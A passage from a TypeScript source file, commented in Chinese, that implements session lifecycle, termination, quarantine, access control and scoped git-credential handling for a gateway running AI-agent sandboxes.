			grantSaveErr ??= new Error("logout pending persistence 未落盘（固定类别）");
			try { this.#audit.append({ kind: "error", sessionId: "system", actor: "system", summary: "close 时 logout pending 持久化仍失败（磁盘 unknown；固定类别）" }); } catch { /* 审计失败不遮 */ }
		}
		this.#closed = true;
		clearInterval(this.#reaper);
		this.#stopGitGrantRenewTimer();
		if (this.#receiptSweeper) clearInterval(this.#receiptSweeper);
		try { this.#authGate.close(); } catch (err) { this.#auditLeak("system", "authGate-close", err); }
		for (const ctrl of this.#authControllers) ctrl.abort();
		this.#authControllers.clear();
		// 一个停不掉的会话不该让整个网关关不掉：抛出去的话后面的 session、
		// WebSocket 与 http server 全都不会被清理，进程挂在那里退不出。
		// 与 #reap 同理，失败要留痕（沙箱可能泄漏），但不能中断收尾。
		for (const [id, s] of this.#sessions) {
			try {
				await s.stop();
			} catch (err) {
				this.#auditLeak(id, this.#owners.get(id) ?? "system", err);
			}
		}
		this.#sessions.clear();
		this.#owners.clear();
		// 必须先断开在途连接：http.close() 要等所有连接关闭才回调，
		// 而 WebSocket 是长连接，不主动断开就会一直等下去。
		for (const client of this.#wss.clients) client.terminate();
		this.#wss.close();
		this.#http.closeAllConnections();
		await new Promise<void>((r) => this.#http.close(() => r()));
		this.#audit.close();
		// S3a：最后释放 stateRoot 独占锁（只删自己 nonce 的锁）
		releaseGatewayLock(this.#lock);
		// H3：grant 持久化失败在全部 finalizers 之后抛出（非零收敛；内存撤销已生效，
		// 磁盘可能残留旧登记 —— 重启后 epoch 新 + 旧 jti 恢复 entry 仍拒，fail-closed）
		if (grantSaveErr !== null) throw grantSaveErr;
	}

	get sessionCount(): number {
		return this.#sessions.size;
	}

	/**
	 * 回收空闲与已死的会话。
	 *
	 * 三件事都要做，缺一件就成了「沙箱泄漏」：
	 * 1. 从表里删掉（否则 maxSessions 会被僵尸占满）
	 * 2. 真的把执行后端停掉，**并检查它有没有停成功** ——
	 *    容器/Pod 停不掉时会话已经从表里消失，没人再会去收它
	 * 3. 留痕。「因空闲被回收」与「自己结束」在审计里必须能分辨，
	 *    否则运维只看到会话没了、不知道为什么
	 */
	async #reap(): Promise<void> {
		if (this.#closed) return;
		this.#flushPendingLogoutPersistence(); // R57-5：任何 await 前重试（git+browser 独立；无论 gitGrants 是否配置都覆盖 browser）
		const idleLimit = this.#cfg.idleTimeoutMs ?? 30 * 60_000;
		for (const [id, session] of [...this.#sessions]) {
			const idle = session.idleMs > idleLimit;
			if (session.alive && (!idle || session.busy)) continue;
			// **delete 的返回值就是并发闸**：setInterval 不等上一次跑完，
			// 上一轮的陈旧快照会在 await 之后重新轮到已被这一轮收走的会话，
			// 于是同一个容器被 docker rm 两次 —— 第二次必然「no such container」，
			// 被记成一条假的泄漏告警。deny 类告警一旦开始出假阳性，规则就废了。
			if (!this.#sessions.delete(id)) continue;
			const owner = this.#owners.get(id) ?? "system";
			this.#owners.delete(id);
			this.#pushApprovalRegistry?.dropSession(id); // W22-r2：空闲回收同收该会话 push 审批

			// session.end 只由 session.stop() 写一条，原因从这里传进去。
			// 两处各写一条会让 SIEM 按 event.type:"end" 统计的会话数翻倍
			// W16：非空闲终止（会话已终结，非空闲回收）带显式工作区释放意图 ——
			// 停前已死的会话（启动失败）由 Session 的「停前存活」守卫保守跳过，
			// 空闲回收必须保留工作区 PVC（durable 会话 attach 时复用）。
			try {
			// W16-r3：终止闸内的会话（意图写失败路径：不摘表、不删 PVC）随回收只停执行 ——
			// 不带释放意图（终止意图未落盘，重启后按「未终止」一致态恢复），闸继续拒绝接入；
			// 其余语义（空闲保留 PVC / 非空闲终结带释放）不变
			const gated = this.#terminating.has(id);
				await session.stop(idle ? `空闲 ${Math.round(session.idleMs / 1000)}s 被网关回收` : gated ? "终止闸内的会话被网关回收（终止意图未落盘，工作区 PVC 保留）" : "会话已终止", idle || gated ? undefined : { releaseWorkspace: true });			} catch (err) {
				this.#auditLeak(id, owner, err);
			}
			for (const conn of transports.get(session) ?? []) conn.ws.close(idle ? 1012 : 4003, idle ? "空闲会话请重连" : "会话已终止");
			// close() 可能在 await 期间跑完并关掉了审计 fd
			if (this.#closed) return;
		}
	}

	/**
	 * 记一条「沙箱可能泄漏」。会话已经从表里删了，没人再会去收它，
	 * 而容器还持有工作区与代理 token —— 吞掉它等于让它无限期存活。
	 */
	#auditLeak(sessionId: string, actor: string, err: unknown): void {
		this.#tryAudit({
			kind: "error",
			sessionId,
			actor,
			summary: `清理失败，沙箱可能泄漏：${err instanceof Error ? err.message : String(err)}`,
			verdict: "deny",
		});
	}

	/**
	 * 写审计但不让失败冲出调用点。
	 * append 会 fdatasync，磁盘满或 fd 已关（close 与在途 reap 竞态）都会抛 ——
	 * 抛出去的话整轮清理会在半路中断，而那正是本该被清理的东西最多的时候。
	 */
	#tryAudit(input: Parameters<AuditLog["append"]>[0]): void {
		try {
			this.#audit.append(input);
		} catch (err) {
			console.error("写审计失败:", err instanceof Error ? err.message : err);
		}
	}

	#onConnection(ws: WebSocket, req: IncomingMessage, identity: { actor: string; principal?: Principal; expiresAt: number; sid?: string }): void {
		if (this.#revoked.has(identity.actor) || (identity.principal && this.#revoked.has(identity.principal.id)) || identity.expiresAt <= Date.now()) {
			closeWith(ws, "凭证已吊销或已过期", this.#limits);
			return;
		}
		try { this.#acceptConnection(ws, req, identity); } catch { closeWith(ws, "会话接入失败", this.#limits); }
	}

	/**
	 * S3d（handoff §3.3 第 5 条）：既有会话目录的 meta.json 缺失或损坏 → 不得当新会话、
	 * 不得让后来的连接成为新 owner。首次触碰时写 quarantined 标记（0600 tmp+rename）+
	 * 固定类别审计留痕，此后该会话的一切接入都被拒绝；处置权只在运维（本片无运维命令）。
	 * 返回 true = 该会话已隔离，调用方必须拒绝接入。
	 */
	#quarantineIfBroken(sessionId: string): boolean {
		const sessionDir = join(this.#stateRoot, "sessions", sessionId);
		try {
			if (!statSync(sessionDir).isDirectory()) return false; // 目录不存在：正常新建路径
		} catch {
			return false;
		}
		const markerFile = join(sessionDir, "quarantined.json");
		if (existsSync(markerFile)) return true; // 已隔离：一律拒绝（仅运维可清除）
		const metaFile = join(sessionDir, "meta.json");
		let reason: "meta_missing" | "meta_corrupt" | undefined;
		if (!existsSync(metaFile)) {
			// meta 缺失 ≠ 一律隔离：#buildSession 的建目录与 meta 落盘之间存在崩溃窗口，
			// 且部署面会预先 mkdir 空的 sessions/<sid> 再接入。此时目录里只可能有写一半的
			// 临时文件 —— meta 的 tmp 实际名为 meta.json.tmp（#buildSession：metaFile + ".tmp"），
			// 与账本等 *.pid.*.tmp 同理（session.sqlite/-wal/-shm、prompt-ledger.json 都在其后
			// 的 start() 才产生）—— 空目录（或仅剩 *.tmp 残留）视为未创建，走正常新建。
			const meaningful = readdirSync(sessionDir).filter((name) => !name.endsWith(".tmp"));
			if (meaningful.length === 0) return false;
			reason = "meta_missing";
		} else {
			try {
				JSON.parse(readFileSync(metaFile, "utf8"));
			} catch {
				reason = "meta_corrupt";
			}
		}
		if (!reason) return false;
		try {
			// 并发首触可能都写：内容只差时间戳，语义相同（标记存在即拒绝）
			const tmp = `${markerFile}.${process.pid}.${randomUUID()}.tmp`;
			writeFileSync(tmp, JSON.stringify({ sessionId, reason, quarantinedAt: new Date().toISOString() }), { mode: 0o600 });
			renameSync(tmp, markerFile);
			try { chmodSync(markerFile, 0o600); } catch { /* 刚以 0600 写入；chmod 兑底失败不影响语义 */ }
		} catch { /* 标记写失败不放宽：仍然拒绝，审计留痕兜底 */ }
		this.#tryAudit({ kind: "error", sessionId, actor: "system", summary: `会话元数据${reason === "meta_missing" ? "缺失" : "损坏"}，标记 quarantined（固定类别；仅运维可处理），拒绝接入`, verdict: "deny" });
		return true;
	}

	/**
	 * W16-r1：显式终止过的会话目录里有 terminated 标记。返回终止状态：
	 * "terminated" = 已完成（attach 一律拒绝，durable：含网关重启后）；
	 * "terminating" = 意图在案但资源释放未确认完成 —— 同样拒绝接入，并由调用方
	 * 触发后台重试释放（删 Pod/PVC，删 PVC 前核验 session-id 注解）；成功后转
	 * terminated。文件缺失/不可读 = undefined（未终止）。
	 */
	#terminationStateOf(sessionId: string): "terminated" | "terminating" | undefined {
		try {
			const parsed = JSON.parse(readFileSync(join(this.#stateRoot, "sessions", sessionId, "terminated.json"), "utf8")) as { state?: string };
			return parsed.state === "terminating" ? "terminating" : "terminated";
		} catch {
			return undefined;
		}
	}

	/**
	 * W16-r2：写 durable 终止状态（0600 tmp+rename，与 quarantined 同纪律）。
	 * state=terminating（意图先行）与 state=terminated（收尾完成）两态共用本文件。
	 * 返回 false = 写失败（磁盘满/权限等）：调用方不得摘表、不得释放工作区 PVC
	 * （仍会停执行并清理 Pod），会话保持在终止闸内拒绝接入（至少本进程内；重启后
	 * 无标记 → 按"未终止"一致态恢复 —— 工作区 PVC 与 durable 元数据仍在，状态自洽）。
	 */
	#writeTerminationState(sessionId: string, state: "terminating" | "terminated", actor: string): boolean {
		const sessionDir = join(this.#stateRoot, "sessions", sessionId);
		const markerFile = join(sessionDir, "terminated.json");
		try {
			mkdirSync(sessionDir, { recursive: true });
			const tmp = `${markerFile}.${process.pid}.${randomUUID()}.tmp`;
			writeFileSync(tmp, JSON.stringify({ sessionId, state, terminatedBy: actor, terminatedAt: new Date().toISOString() }), { mode: 0o600 });
			renameSync(tmp, markerFile);
			try { chmodSync(markerFile, 0o600); } catch { /* 刚以 0600 写入；chmod 兑底失败不影响语义 */ }
			return true;
		} catch {
			return false;
		}
	}

	/**
	 * W16-r3：session.end（owner 显式终止）的网关侧收尾。顺序不可换：
	 * ① 同步终止闸（第一个 await 前）—— 清理窗口内同 ID attach/旧连接命令一律拒绝
	 *   （旧连接的逐命令拒绝在 attach 分派闸 opts.isTerminated），摘表按 Session 实例
	 *   比较（表中已是别的实例 → 本命令作废，不动作不误伤）；
	 * ② **先可靠持久化终止意图**（terminated.json state=terminating）—— 写失败则
	 *   停止执行并清理 Pod、工作区 PVC 保留、**不摘表**（会话仍在 sessions 表中受
	 *   空闲回收与 Gateway.close 管理，不脱管）：关闭会话全部连接（4003）、
	 *   返回失败（调用方不发成功关闭码），闸保持拒绝接入（重启后无标记 → 按「未终止」
	 *   一致态恢复，工作区 PVC 与 durable 元数据仍在，状态自洽）；
	 * ③ 按实例摘表 → 停执行/删 Pod/删 PVC（Session.stop({releaseWorkspace:true})）；
	 * ④ 更新为 terminated，关会话全部连接（4003）。
	 * 幂等：闸已命中（终止中/已终止）时重复 session.end 无新增动作返回；释放已失败
	 * 过的（#terminationFailed）同时触发受单飞保护的后台重试释放（W16-r3 P2：同进程
	 * 内故障恢复后可收口，不再只能等重启扫描）。stop 失败时意图停留在 terminating、
	 * 置入 #terminationFailed（attach/重复 end/重启遇之重试释放并转 terminated，见
	 * #retryPendingTermination），返回失败不回滚终止语义。
	 */
	async #handleSessionEndCommand(session: Session, actor: string): Promise<"ok" | "intent-write-failed" | "release-failed"> {
		const sessionId = session.sessionId;
		if (this.#terminating.has(sessionId)) {
			// 终止中/已终止：幂等返回（无新增动作）。释放已失败过的：触发后台重试释放
			//（单飞在途时不叠加）—— 与 attach 入口同款（W16-r3 P2）
			if (this.#terminationFailed.has(sessionId)) this.#retryPendingTermination(sessionId);
			return "ok";
		}
		this.#terminating.add(sessionId);
		const current = this.#sessions.get(sessionId);
		if (current !== session) {
			// 表中实例已非本实例（同 ID 被接管/已收走的极端竞态）：本 end 视为过期
			// 命令 —— 摘除闸（闸是本实例终止的产物，不得误伤接管者）、不动表、
			// 不做任何资源操作（旧实例的 stop/cleanup 不得作用于别的实例）。
			this.#terminating.delete(sessionId);
			this.#tryAudit({ kind: "error", sessionId, actor, summary: "session.end 到达时会话已由其他实例接管，本终止命令作废（固定类别）", verdict: "deny" });
			return "ok";
		}
		if (!this.#writeTerminationState(sessionId, "terminating", actor)) {
			this.#tryAudit({ kind: "error", sessionId, actor, summary: "终止意图写入失败（terminated.json state=terminating）：工作区 PVC 未释放、未摘表；已停执行并清理 Pod、关闭全部连接，闸保持拒绝接入（重启后按未终止一致态恢复，工作区 PVC 与 durable 元数据仍在）（固定类别）", verdict: "deny" });
			try {
				await session.stop("终止意图写入失败，停止执行（工作区 PVC 保留）");
			} catch (err) {
				this.#tryAudit({ kind: "error", sessionId, actor, summary: `意图写失败后的停执行失败：${err instanceof Error ? err.message : String(err)}（会话仍在表中，由空闲回收/Gateway.close 收束）（固定类别）`, verdict: "deny" });
			}
			for (const conn of transports.get(session) ?? []) conn.ws.close(4003, "会话终止未完成：终止意图未落盘、工作区 PVC 未释放");
			return "intent-write-failed";
		}
		// W16-r3：意图已可靠落盘才摘表（round-3 P1：写失败不摘表 —— 会话仍在 sessions
		// 表中受空闲回收与 Gateway.close 管理，不脱管；闸保持拒绝接入）。摘表后本实例
		// 的收尾无人再管，释放失败由 #retryPendingTermination 接手。
		this.#sessions.delete(sessionId);
		this.#owners.delete(sessionId);
		// W22-r2：会话销毁即回收该会话的 push 审批记录（待审批广播 resolved；死会话的
		// 记录不可能再被消费——消费匹配依赖活会话登记，拒绝方向不变）
		this.#pushApprovalRegistry?.dropSession(sessionId);
		try {
			await session.stop(`会话被 owner ${actor} 显式终止`, { releaseWorkspace: true });
		} catch (err) {
			// stop/释放失败：意图已在案（terminating），attach/重启会重试释放并转 terminated；
			// 此处不转 terminated、不放宽（卷可能仍在，属泄漏候选，审计留痕）
			this.#terminatingSessions.set(sessionId, session); // 供重试收口后关闭连接
			this.#terminationFailed.add(sessionId); // W16-r3：闸内的 attach/重复 end 触发同进程后台重试释放
			this.#auditLeak(sessionId, actor, err);
			return "release-failed";
		}
		this.#writeTerminationState(sessionId, "terminated", actor);
		for (const conn of transports.get(session) ?? []) conn.ws.close(4003, "会话已终止");
		return "ok";
	}

	/**
	 * W16-r2：terminating 意图的重试释放（attach/启动时发现上次终止未完成）。
	 * 删 Pod（同 cleanup 语义）→ 删 PVC（releaseWorkspace 内核验 session-id 注解，
	 * 不匹配固定拒绝）→ 成功转 terminated；失败保持 terminating（下次再试），
	 * 审计留痕。拒绝接入在两个入口同步发生（不等待本重试）。
	 */
	#retryPendingTermination(sessionId: string): void {
		if (this.#terminationRetryInFlight.has(sessionId)) return;
		this.#terminationRetryInFlight.add(sessionId);
		this.#terminationFailed.delete(sessionId); // 重试开始即清除失败标记（再失败由 catch 置回）
		void (async () => {
			try {
				await this.#cfg.backend?.cleanup?.(sessionId);
				await this.#cfg.backend?.releaseWorkspace?.(sessionId);
			} catch (err) {
				this.#terminationFailed.add(sessionId); // 保持失败标记：下次 attach/重复 end 继续触发重试
				this.#tryAudit({ kind: "error", sessionId, actor: "system", summary: `terminating 意图重试释放失败，保持拒绝接入待下次重试（固定类别）：${err instanceof Error ? err.message : String(err)}`, verdict: "deny" });
				return;
			}
			this.#writeTerminationState(sessionId, "terminated", "system");
			this.#tryAudit({ kind: "session.end", sessionId, actor: "system", summary: "terminating 意图的释放重试完成（Pod/PVC 已清理），终止标记转 terminated" });

			// 重试收口后关闭该会话残留连接：初始 end 释放失败时连接保持（r2 语义），
			// durable 已转 terminated，旧连接不得继续驻留（按终止语义 4003 关闭）
			const sess = this.#terminatingSessions.get(sessionId);
			this.#terminatingSessions.delete(sessionId);
			if (sess) for (const conn of transports.get(sess) ?? []) conn.ws.close(4003, "会话已终止");		})().finally(() => this.#terminationRetryInFlight.delete(sessionId));
	}

	/**
	 * W16-r2：启动时扫描遗留的 terminating 意图（上次终止在写意图后、转 terminated
	 * 前崩溃/重启）：后台重试释放并转 terminated。接入拒绝由 attach 的持久标记检查
	 * 承担，无需在此逐会话建闸。
	 */
	#resumePendingTerminations(): void {
		const sessionsDir = join(this.#stateRoot, "sessions");
		let ids: string[];
		try {
			ids = readdirSync(sessionsDir);
		} catch {
			return; // 目录不存在：无会话历史
		}
		for (const id of ids) {
			if (this.#terminationStateOf(id) === "terminating") {
				this.#tryAudit({ kind: "error", sessionId: id, actor: "system", summary: "启动时发现未完成的 terminating 终止意图，后台重试释放（固定类别）" });
				this.#retryPendingTermination(id);
			}
		}
	}

	#acceptConnection(ws: WebSocket, req: IncomingMessage, identity: { actor: string; principal?: Principal; expiresAt: number; sid?: string }): void {
		const url = new URL(req.url ?? "/", "http://localhost");
		// actor 来自服务端认证结果；demo 下是客户端自报，production 下是 issuer|sub
		const actor = identity.actor;
		const requested = url.searchParams.get("session");
		// S5e：游标化轻量重连握手参数（均可选；缺失或形状非法一律视为未携带 → 走全量快照，
		// 旧客户端行为不变）。lastSeq/epoch 不是凭据（epoch 只是 Session 实例标识），仍按
		// 站内参数纪律做字符集白名单
		const lastSeqRaw = url.searchParams.get("lastSeq");
		const epochRaw = url.searchParams.get("epoch");
		const resume = lastSeqRaw !== null && epochRaw !== null && /^\d{1,15}$/.test(lastSeqRaw) && RESUME_EPOCH_SAFE.test(epochRaw)
			? { lastSeq: Number(lastSeqRaw), epoch: epochRaw }
			: undefined;
		const attachOpts: AttachOpts = {
			limits: this.#limits,
			conns: this.#conns,
			expiresAt: identity.expiresAt,
			sid: identity.sid,
			principal: identity.principal,
			revoked: this.#revoked,
			isAuthorized: (a, meta) => this.#isAuthorized(a, identity.principal, meta),
			isPrincipalId: this.#cfg.auth?.isPrincipalId?.bind(this.#cfg.auth),
			gatewayDraining: () => this.#draining || this.#closed,
			handleCreate: (conn, cmd, actor) => this.#handleCreateCommand(conn, cmd, actor),
			handleSessionEnd: (session, actor) => this.#handleSessionEndCommand(session, actor),
			// W16-r3：旧连接命令分派闸的终止判据（内存闸命中或 durable terminating/terminated）
			isTerminated: (sid) => this.#terminating.has(sid) || this.#terminationStateOf(sid) !== undefined,
			...(resume ? { resume } : {}),
		};

		if (requested !== null && !SESSION_ID.test(requested)) {
			// sessionId 参与工作区路径拼接：`../../..` 能把 agent 的 cwd
			// 指到网关主机上任意目录，顺带让所有按仓库相对路径写的策略脱靶
			closeWith(ws, "非法的 session id", this.#limits);
			return;
		}

		if (requested) {
			// W16-r2 终止闸：终止中（清理在途）的会话不可重接 —— 清理窗口内同 ID
			// attach 命中闸即拒绝（4003），不得重建实例（否则旧实例的清理会误删新实例同名资源）。
			if (this.#terminating.has(requested)) {
				// W16-r3：清理已失败（非在途）→ 触发单飞后台重试释放；拒绝接入不变
				if (this.#terminationFailed.has(requested)) this.#retryPendingTermination(requested);
				closeWith(ws, "会话已被 owner 显式终止（终止中），拒绝接入（固定类别）", this.#limits);
				return;
			}
			// W16-r1/r2：显式终止过的会话一律拒绝接入（durable 标记在案，含网关重启后）；
			// 意图停在 terminating（上次终止未完成）时同时触发后台重试释放。
			const termination = this.#terminationStateOf(requested);
			if (termination) {
				if (termination === "terminating") this.#retryPendingTermination(requested);
				closeWith(ws, "会话已被 owner 显式终止（durable 标记在案），拒绝接入（固定类别）", this.#limits);
				return;
			}
			// S3d：既有会话目录 meta.json 缺失/损坏 → quarantined，拒绝接入（不得成为新 owner）
			if (this.#quarantineIfBroken(requested)) {
				closeWith(ws, "会话元数据缺失或损坏，会话已隔离（quarantined），拒绝接入（固定类别；交运维处理）", this.#limits);
				return;
			}
			const metaFile = join(this.#cfg.stateRoot ?? this.#cfg.workspaceRoot + ".state", "sessions", requested, "meta.json");
			if (existsSync(metaFile)) {
				const diskMeta: Meta = JSON.parse(readFileSync(metaFile, "utf8"));
				if (!roleOf(diskMeta, actor) || !this.#isAuthorized(actor, identity.principal, diskMeta)) {
					closeWith(ws, "无权接入该会话", this.#limits);
					return;
				}
			}
		}

		const existing = requested ? this.#sessions.get(requested) : undefined;
		if (existing) {
			const meta = metas.get(existing)!.data;
			if (!roleOf(meta, actor) || !this.#isAuthorized(actor, identity.principal, meta)) {
				// 会话 id 会出现在 URL、日志与审计里；仅凭知道 id 就能接管
				// 别人的会话（发 prompt、批准别人挂起的审批）是越权
				closeWith(ws, "无权接入该会话", this.#limits);
				return;
			}
			// R55-B：现存 agent session attach 分支同样按服务端验证 sid 登记 logout 关联；
			// 同 principal owner 的可信重认证（已验 identity.expiresAt）可更新 captured 上限
			//（不借不同 collaborator 的 expiry：principal 字串精确匹配）。
			if (this.#cfg.gitGrants && identity.sid) linkBrowserSid(this.#gitGrantSessionsByBrowserSid, identity.sid, requested!);
			if (this.#cfg.gitGrants && identity.principal) {
				const ownerPrincipal = `${identity.principal.issuer}|${identity.principal.subject}`;
				const entry = this.#gitGrantActive.get(requested!);
				if (entry && entry.principal === ownerPrincipal && (entry.maxExpAt === null || entry.maxExpAt === undefined || identity.expiresAt > entry.maxExpAt)) {
					entry.maxExpAt = identity.expiresAt;
					try { this.#saveGitGrantRegistry(); } catch { /* fallible：登记更新失败时内存 cap 已升——离线 renew 用内存值，仍不越认证期限 */ }
				}
			}
			attach(ws, existing, actor, attachOpts);
			return;
		}

		if (this.#sessions.size >= (this.#cfg.maxSessions ?? 50)) {
			closeWith(ws, "会话数已达上限", this.#limits);
			return;
		}

		const sessionId = requested ?? randomUUID();
		// S3b：隐式【首次创建】同样写 receipt（operationId 由服务器生成，auto- 前缀）——崩溃后同样能判
		// outcome_unknown，不把「目录已存在」误当成功。重启后 re-attach 到既有会话不是创建，不写收据。
		// scope 解析是纯服务端计算、不是外部副作用，先于收据落盘完成 —— 收据与审计从首条起就带归属。
		const metaFilePath = join(this.#stateRoot, "sessions", sessionId, "meta.json");
		const freshCreation = !existsSync(metaFilePath);
		let scope: { repo: string; team: string };
		try {
			scope = this.#resolveCreationScope(actor, identity.principal, metaFilePath);
		} catch (err) {
			closeWith(ws, err instanceof CreateDeniedError ? err.message : "会话接入失败", this.#limits);
			return;
		}
		const autoReceipt = freshCreation
			? this.#newReceipt(`auto-${randomUUID()}`, "", actor,
				identity.principal ? `${identity.principal.issuer}|${identity.principal.subject}` : actor, sessionId)
			: undefined;
		if (autoReceipt) {
			this.#receipts.save(autoReceipt);
			this.#tryAudit({ kind: "session.create", sessionId, actor, repo: scope.repo, team: scope.team, summary: `创建受理 ${autoReceipt.operationId} stage=accepted` });
		}
		let built: { session: Session; metadata: Meta };
		try {
			built = this.#buildSession(sessionId, actor, identity, scope);
		} catch (err) {
			if (autoReceipt) this.#failReceipt(autoReceipt, err, scope);
			closeWith(ws, err instanceof CreateDeniedError ? err.message : "会话接入失败", this.#limits);
			return;
		}
		const session = built.session;
		if (autoReceipt) {
			this.#stampReceipt(autoReceipt, "workspace_ready");
			this.#tryAudit({ kind: "session.create", sessionId, actor, repo: scope.repo, team: scope.team, summary: `创建 ${autoReceipt.operationId} stage=workspace_ready` });
		}
		attach(ws, session, actor, attachOpts);
		// **必须接住**：start() 的失败路径里会 await this.stop()，而 stop 在
		// 清理失败时会 throw。不接的话一个会话的清理失败会打死整个多租户网关
		// —— 那比静默泄漏一个容器严重得多。
		const started = session.start().then(
			() => {
				if (autoReceipt) {
					this.#stampReceipt(autoReceipt, "harness_ready", "created");
					this.#tryAudit({ kind: "session.create", sessionId, actor, repo: scope.repo, team: scope.team, summary: `创建 ${autoReceipt.operationId} stage=harness_ready` });
				}
			},
			(err) => { if (autoReceipt) this.#failReceipt(autoReceipt, err, scope); throw err; },
		);
		void started.catch((err: unknown) => this.#auditLeak(sessionId, "gateway-start", err));
	}

	/**
	 * S3b：会话创建核心（scope 落盘 → meta 落盘 → git grant → Session 构造 + 登记）。
	 * 从隐式 attach 创建路径原样抽出，显式 create 复用同一条流水线。
	 * 不 attach、不 start。固定拒绝抛 CreateDeniedError（message 面向客户端，可直接回显）；
	 * 其余异常向调用方传播。原 closeWith 拒绝点改为抛错，由调用方按各自通道拒绝。
	 */
	#buildSession(sessionId: string, actor: string, identity: { principal?: Principal; expiresAt: number; sid?: string }, scope: { repo: string; team: string }): { session: Session; metadata: Meta } {
		const ownerDir = join(this.#stateRoot, "sessions", sessionId);
		const metaFile = join(ownerDir, "meta.json");
		mkdirSync(ownerDir, { recursive: true });
		const metadata: Meta = existsSync(metaFile) ? JSON.parse(readFileSync(metaFile, "utf8")) : {
			id: sessionId, owner: actor, ...scope, createdAt: new Date().toISOString(), members: { [actor]: "owner" },
		};
		if (!existsSync(metaFile)) { writeFileSync(metaFile + ".tmp", JSON.stringify(metadata)); renameSync(metaFile + ".tmp", metaFile); }
		// B2：新会话签发 scoped git grant（read 恒有；write 由部署面 allowPush 决定——
		// 无 allowPush 镜像/无 writeRefs 时 write 恒不签发，签发端锁死）。grant 串只进
		// wiring.gitProxyToken（沙箱 HOME 外 .gitconfig），不进任何客户端可见面。
		let gitGrantToken: string | undefined;
		if (this.#cfg.gitGrants) {
			// R72-C3（合同 A2）：grant.repo 必须与代理 parsePath 名全等——由服务端配置的
			// repoUrl 推导 SCM 仓库名（host/path），且必须在 gitGrants.repos 登记才签发。
			// 策略作用域标签（metadata.repo）不是 SCM 仓库，不得混用（demo-app ≠ 代理名）。
			const scmRepo = scmGrantRepo(this.#cfg.repoUrl, this.#cfg.gitGrants.repos);
			if (!scmRepo) {
				throw new CreateDeniedError("git grant 签发拒绝：repoUrl 未配置或未在 gitGrants.repos 登记（fail-closed，固定类别）");
			}
			gitGrantToken = this.#issueGitGrant(sessionId, identity.principal ? `${identity.principal.issuer}|${identity.principal.subject}` : actor, metadata.team, scmRepo, metadata.aclVersion ?? 1, identity.expiresAt);
			// R-Q52-2：登记服务端验证得到的 browser sid ↔ agent session 关联（logout 撤权依据）
			if (identity.sid) linkBrowserSid(this.#gitGrantSessionsByBrowserSid, identity.sid, sessionId);
		}
		let session: Session;
		session = new Session({
			sessionId,
			actor: metadata.owner,
			repo: metadata.repo,
			team: metadata.team,
			workspace: join(this.#cfg.workspaceRoot, sessionId),
			stateDirectory: ownerDir,
			policyFile: this.#cfg.policyFile,
			audit: this.#audit,
			...(this.#cfg.promptLedgerMaxEntries !== undefined ? { promptLedgerMaxEntries: this.#cfg.promptLedgerMaxEntries } : {}),
			// S5a：有界 tail/分页上限透传（未配置时用 Session 默认 200 项 / 1MiB）
			...(this.#cfg.historyTail !== undefined ? { historyTail: this.#cfg.historyTail } : {}),
			// S5b：tools 出口上限透传（未配置时用 Session 默认 200 项 / 512KiB）
			...(this.#cfg.toolsTail !== undefined ? { toolsTail: this.#cfg.toolsTail } : {}),
			model: this.#cfg.model,
			// S4c：scoped 签发密钥下发到会话（Session #start 内按调用 mint；未配置时零影响）
			...(this.#modelScopedKey !== undefined ? { modelScopedKey: this.#modelScopedKey } : {}),
			approvalTimeoutMs: this.#cfg.approvalTimeoutMs,
			wiring: this.#cfg.wiring,
			// HOME 放在 workspace 之外：放在里面的话，agent 一句
			// git add -A && git commit 就把含 token 的 .gitconfig 提交进仓库
			sandboxHome: join(this.#cfg.workspaceRoot, ".homes", sessionId),
			repoUrl: this.#cfg.repoUrl,
			cloneTimeoutMs: this.#cfg.cloneTimeoutMs,
			backend: this.#cfg.backend,
			// 提交身份带上会话发起人，上游提交可归属到具体的人
			...(this.#cfg.wiring ? { wiring: { ...this.#cfg.wiring, authorEmail: actor, ...(gitGrantToken ? { gitProxyToken: gitGrantToken } : {}) } } : {}),
			// B2 生命周期钩子：dispose/acl 变更先撤登记与 jti（持久化）再继续 cleanup
			...(this.#cfg.gitGrants ? {
				onDisposed: () => this.#revokeGitGrantSession(sessionId),
				onAclChanged: (v: number) => {
					// R74（round-12 §3 方案 a）：acl 变更先撤销旧 grant（A6 fail-closed 不可放宽：
					// 旧 aclVersion 必须失效），会话仍存活且 owner 仍被授权时立即以新 aclVersion
					// 重签并投递沙箱 HOME（复用 renew 同缝事务）——「运行中 share 新增审批人」后
					// push 不再必然 403。任一步失败：旧不复活、新不可用 + 回调侧固定类别审计。
					// owner 被吊销/无权/会话已死：只撤销不重签（纵深防御）。
					const prior = this.#gitGrantActive.get(sessionId);
					const scope = prior ? { principal: prior.principal, tenant: prior.tenant, repo: prior.repo, maxExpAt: prior.maxExpAt ?? null } : null;
					this.#revokeGitGrantSession(sessionId); // 旧 jti 全撤 + 持久化（先于重签）
					if (!scope) return; // 本就无 grant：无旧可撤也无从重签
					const session = this.#sessions.get(sessionId);
					const owner = this.#owners.get(sessionId);
					if (!session || !session.alive || !owner || this.#revoked.has(owner) || this.#revoked.has(scope.principal)) return;
					if (!this.#isAuthorized(owner, this.#livePrincipal(owner), metas.get(session)!.data)) return;
					this.#remintGitGrant(sessionId, owner, scope, v);
				},
				// R51 H4：初始 aclVersion 在 mint/构造时正确建立；attach 重建同值重设不触发 revoke
				aclVersion: metadata.aclVersion ?? 1,
			} : {}),
			isProduction: this.#cfg.mode === "production",
			getRole: (a: string) => roleOf(metas.get(session)?.data ?? metadata, a),
			// W22：push 审批接线（存在 registry 时注入；方法绑定本会话 id，decide 时登记
			// aclVersion 由网关侧鲜取，会话销毁/换权后自然失配）
			...(this.#pushApprovalRegistry ? {
				pushApprovals: {
					has: (id: string): boolean => this.#pushApprovalRegistry!.has(id, sessionId),
					listPending: () => this.#pushApprovalRegistry!.listPending(sessionId),
					decide: (id: string, decision: "allow" | "deny", actor: string, opts: { approverPrincipal?: string; approverRole?: Role; isAuthorized?: (a: string) => boolean }): Promise<unknown> =>
						// 当前 aclVersion 在裁决时鲜取（会话换权/销毁后自然失效）
						Promise.resolve(this.#pushApprovalRegistry!.decide(id, decision, actor, { sessionId, ...opts, currentAclVersion: this.#gitGrantActive.get(sessionId)?.aclVersion })),
				},
			} : {}),
			getPrincipal: (a: string) => {
				const activeConn = [...(transports.get(session) ?? [])].find((c) => c.actor === a && !c.closed && !c.revoked)
					?? [...this.#conns].find((c) => c.actor === a && !c.closed && !c.revoked);
				const p = activeConn?.principal;
				return p ? `${p.issuer}|${p.subject}` : (activeConn?.principal?.id ?? a);
			},
			isAuthorized: (a: string): boolean => {
				const activeConn = [...(transports.get(session) ?? [])].find((c) => c.actor === a && !c.closed && !c.revoked)
